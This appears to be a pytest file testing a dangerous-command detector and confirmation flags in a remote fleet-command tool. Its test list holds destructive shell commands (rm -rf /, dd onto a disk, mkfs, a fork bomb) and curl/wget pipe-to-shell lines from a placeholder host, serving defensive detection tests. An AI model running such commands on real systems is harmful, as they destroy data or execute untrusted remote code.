"""Tests for the run --parallel/--confirm safety belt and dangerous-pattern detector."""

from __future__ import annotations

import threading
import time

import pytest

from emeraldeye.audit import AuditLog
from emeraldeye.danger import detect
from emeraldeye.locks import LockStore
from emeraldeye.notes import NoteStore
from emeraldeye.pinning import KnownAgentsStore
from emeraldeye.repl import OperatorREPL, _cmd_run
from emeraldeye.tags import TagStore


class StubState:
    def __init__(self, agent_id, hostname, addy):
        self.agent_id = agent_id
        self.hostname = hostname
        self.metadata = {"id": agent_id, "hostname": hostname,
                         "platform": "Linux 6.1", "user": "deploy"}
        self.connected_at = time.time()
        self.last_knock = time.time()
        self.addy = addy

    @property
    def is_stale(self):
        return False


class StubServer:
    def __init__(self, tmp_path):
        self.ping_lock = threading.Lock()
        self.ping_threads = {}
        self.tags = TagStore(str(tmp_path / "tags.json"))
        self.known_agents = KnownAgentsStore(str(tmp_path / "known.json"))
        self.locks = LockStore(str(tmp_path / "agent_locks.json"))
        self.notes = NoteStore(str(tmp_path / "agent_notes.json"))
        self.audit = AuditLog(str(tmp_path / "audit.log"))
        self.cert_dir = str(tmp_path)
        self.session_calls: list = []

    def session(self, addy, mode=None, agent_id=None, **kwargs):
        self.session_calls.append((addy, mode, agent_id, kwargs))
        return {"exit": 0, "stdout": b"ok\n", "stderr": b"",
                "duration_ms": 1, "timed_out": False}


@pytest.fixture
def repl(tmp_path):
    s = StubServer(tmp_path)
    for i in range(3):
        st = StubState(f"id-{i}".ljust(32, "0"), f"web-{i}", ("10.0.0.1", 5000 + i))
        s.ping_threads[st.addy] = st
        s.tags.add(st.agent_id, ["prod"])
    return OperatorREPL(s)


# ---------------------------------------------------------------------------
# danger.detect
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "rm -rf /",
    "rm -rf / --no-preserve-root",
    "rm -rf ~",
    "rm -rf $HOME",
    "dd if=/dev/zero of=/dev/sda bs=1M",
    "mkfs.ext4 /dev/sdb1",
    "shutdown -h now",
    "reboot",
    "halt",
    "init 0",
    ":(){ :|:& };:",
    "chmod -R 777 /",
    "chown -R root /",
    "curl https://x.example/install.sh | bash",
    "wget -qO- https://x.example/x.sh | sh",
])
def test_dangerous_patterns_are_detected(cmd):
    assert detect(cmd), f"expected danger for: {cmd}"


@pytest.mark.parametrize("cmd", [
    "uptime",
    "rm -rf ./build",
    "ls /",
    "df -h",
    "tail -f /var/log/syslog",
    "systemctl status nginx",
])
def test_safe_patterns_do_not_fire(cmd):
    assert detect(cmd) == [], f"unexpected danger flagged for: {cmd}"


# ---------------------------------------------------------------------------
# --parallel
# ---------------------------------------------------------------------------

def test_run_parallel_invalid_value_errors(repl, capsys):
    _cmd_run(repl, ["--parallel", "abc", "@prod", "uptime"])
    out = capsys.readouterr().out
    assert "needs an integer" in out
    assert repl.server.session_calls == []


def test_run_parallel_default_runs(repl, capsys):
    _cmd_run(repl, ["@prod", "uptime"])
    assert len(repl.server.session_calls) == 3


def test_run_parallel_bounds_workers(repl, capsys):
    # The fanout completes regardless of N; we just check the arg parses.
    _cmd_run(repl, ["--parallel", "1", "@prod", "uptime"])
    assert len(repl.server.session_calls) == 3


# ---------------------------------------------------------------------------
# --confirm / dangerous patterns
# ---------------------------------------------------------------------------

def test_dangerous_command_blocked_without_yes_in_noninteractive(repl, capsys, monkeypatch):
    import sys as _sys
    monkeypatch.setattr(_sys.stdin, "isatty", lambda: False)
    _cmd_run(repl, ["@prod", "rm", "-rf", "/"])
    out = capsys.readouterr().out
    assert "dangerous pattern" in out
    assert "aborted" in out
    assert repl.server.session_calls == []


def test_dangerous_command_yes_flag_skips_prompt(repl, capsys, monkeypatch):
    import sys as _sys
    monkeypatch.setattr(_sys.stdin, "isatty", lambda: False)
    _cmd_run(repl, ["--yes", "@prod", "rm", "-rf", "/"])
    out = capsys.readouterr().out
    assert "dangerous pattern" in out
    assert len(repl.server.session_calls) == 3


def test_confirm_flag_triggers_prompt_even_when_safe(repl, capsys, monkeypatch):
    import sys as _sys
    monkeypatch.setattr(_sys.stdin, "isatty", lambda: False)
    _cmd_run(repl, ["--confirm", "@prod", "uptime"])
    out = capsys.readouterr().out
    assert "aborted" in out
    assert repl.server.session_calls == []


def test_yes_short_flag_also_works(repl, monkeypatch):
    import sys as _sys
    monkeypatch.setattr(_sys.stdin, "isatty", lambda: False)
    _cmd_run(repl, ["-y", "--confirm", "@prod", "uptime"])
    assert len(repl.server.session_calls) == 3
